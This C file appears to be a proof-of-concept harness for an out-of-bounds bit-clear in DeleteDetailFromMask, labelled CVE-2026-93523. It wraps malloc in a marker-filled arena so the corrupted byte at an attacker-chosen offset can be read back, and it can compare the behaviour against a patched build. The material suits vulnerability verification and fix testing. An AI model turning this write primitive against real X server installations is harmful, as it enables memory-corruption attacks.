/* Layout build for CVE-2026-93523. The default glibc build has zeros past
 * the 32-byte mask, so a bit-clear (&= ~bit) leaves no visible change even
 * though the store lands out of bounds. This build wraps malloc so the
 * logical 32-byte object sits at the start of a 1 MiB arena pre-filled with
 * 0xA5; the chosen-bit clear is then readable at any chosen offset.
 * The overflowing function itself is still the verbatim fn-vuln.inc.
 * Does NOT change the sink or the index calculation. */
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>

typedef unsigned int Mask;
#define MasksPerDetailMask 8
#define ShiftMask 1
#define LockMask 2
#define ControlMask 4
#define Mod1Mask 8
#define Mod2Mask 16
#define Mod3Mask 32
#define Mod4Mask 64
#define Mod5Mask 128
#define XIAnyModifier (1U << 31)

extern void *__real_malloc(size_t);
extern void __real_free(void *);

static unsigned char *g_arena;
static size_t g_arena_size = 1U << 20;

void *
__wrap_malloc(size_t n)
{
    if (n == sizeof(Mask) * MasksPerDetailMask) {
        g_arena = (unsigned char *) __real_malloc(g_arena_size);
        if (!g_arena)
            return NULL;
        memset(g_arena, 0xA5, g_arena_size);
        return g_arena;
    }
    return __real_malloc(n);
}

void
__wrap_free(void *p)
{
    if (p == g_arena) {
        __real_free(g_arena);
        g_arena = NULL;
        return;
    }
    __real_free(p);
}

#include "fn-vuln.inc"
#ifdef FIXED
#include "gate-fixed.inc"
#endif

int
main(int argc, char **argv)
{
    uint32_t modifier;
    Mask *mask;
    unsigned int idx;
    size_t offset;
    uint32_t before, after, expected;
    const uint32_t marker = 0xA5A5A5A5U;

    if (argc != 2) {
        fprintf(stderr, "usage: %s MODIFIER\n", argv[0]);
        return 2;
    }
    modifier = (uint32_t) strtoul(argv[1], NULL, 0);

#ifdef FIXED
    if (fixed_gate(modifier)) {
        printf("RETURN=1 GATE=BADVALUE MOD=0x%08x SINK=NO\n", modifier);
        return 0;
    }
#endif

    mask = DeleteDetailFromMask(NULL, modifier);
    if (!mask) {
        printf("RETURN=1 ALLOC=FAIL\n");
        return 1;
    }
    idx = MASKIDX(modifier);
    offset = (size_t) idx * sizeof(Mask);
    before = (idx < MasksPerDetailMask) ? ~0U : marker;
    after = mask[idx];
    expected = before & ~BITMASK(modifier);

    printf("RETURN=0 GATE=PASS MOD=0x%08x IDX=%u OFFSET=%zu BIT=%u "
           "WORD_BEFORE=0x%08x WORD_AFTER=0x%08x EXPECTED=0x%08x "
           "CHOSEN_BYTE=0x%02x CHOSEN_OFFSET=%zu SINK=YES MATCH=%s\n",
           modifier, idx, offset, modifier & 31, before, after, expected,
           (unsigned int) ((after >> (((modifier & 31) / 8) * 8)) & 0xff),
           offset + ((modifier & 31) / 8),
           after == expected ? "YES" : "NO");
    free(mask);
    return 0;
}
